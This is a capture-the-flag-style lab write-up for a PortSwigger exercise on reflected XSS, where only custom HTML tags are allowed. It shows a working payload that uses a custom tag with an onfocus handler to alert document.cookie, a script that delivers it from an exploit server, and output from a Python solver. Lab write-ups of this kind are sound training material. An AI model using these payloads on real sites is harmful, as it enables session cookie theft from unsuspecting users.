# Lab: Reflected XSS into HTML context with all tags blocked except custom ones

### Instructions

This lab blocks all HTML tags except custom ones.

To solve the lab, perform a cross-site scripting attack that injects a custom tag and automatically alerts `document.cookie`. 

### Solution

Trying a generic XSS payload like:

```html
<script>alert(document.cookie)</script>
```

We get the error:

```
"Tag is not allowed"
```

And bruteforcing a valid tag fails as well.

Testing this further we find we can create a custom tag (test), and using the exploit server deliver the payload:

```
<script>
location = 'https://0a7400a604240662809d08db00430099.web-security-academy.net/?search=%3Ctest+onfocus%3D%27alert(document.cookie)%27+id%3D%27x%27+tabindex%3D%271%27%3E#x'
</script>
```

This marks the lab as solved.


### Python Solution

See `xss_15.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_15_reflected_xss_into_html_context_with_all_tags_blocked_except_custom_ones]
└─$ python xss_15.py https://0aac00ac0491aa3480e26ce900610053.web-security-academy.net/
[+] Found exploit server: https://exploit-0a2c00250459aa8e80096b16018d00c7.exploit-server.net
[+] Stored exploit
[+] Lab solved!
```